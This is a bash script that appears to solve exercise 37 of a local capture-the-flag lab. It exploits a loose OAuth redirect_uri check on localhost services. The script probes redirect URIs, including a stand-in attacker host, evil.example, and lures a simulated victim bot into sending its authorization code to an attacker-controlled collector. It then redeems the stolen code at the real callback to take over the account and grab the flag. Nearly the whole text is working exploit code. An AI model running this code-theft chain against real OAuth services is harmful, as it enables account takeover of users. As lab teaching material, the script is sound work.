#!/usr/bin/env bash
# 37 OAuth redirect_uri from a Kali terminal: test redirect_uri values with curl (no redirects followed),
# send the victim a link that redirects their code to us, redeem it at the real callback.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001; AUTH=$T/oauth/provider/authorize
curl -s -X POST $A/reset >/dev/null
for uri in http://evil.example/cb http://localhost:5000/other $A/collect; do
  printf '%-30s -> %s\n' "$uri" "$(curl -s -o /dev/null -w '%{http_code} %{redirect_url}' -b provider_user=player -G $AUTH --data-urlencode client_id=shop --data-urlencode "redirect_uri=$uri")"
done
link="$AUTH?client_id=shop&redirect_uri=$(jq -rn --arg u "$A/collect" '$u|@uri')&state=x"
curl -s -G $T/bot/visit --data-urlencode demo=37 --data-urlencode "url=$link" | jq -c .
sleep 1; code=$(curl -s $A/log | jq -r '.[] | .args.code // empty' | head -1); echo "[*] leaked code: $code"
J=/tmp/wk/w37.jar; rm -f $J
curl -s -c $J -b $J -G $T/oauth/client/callback --data-urlencode "code=$code" | head -c 120; echo
curl -s -b $J $T/oauth/client/me | tee /tmp/wk/w37; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w37 | head -1)"
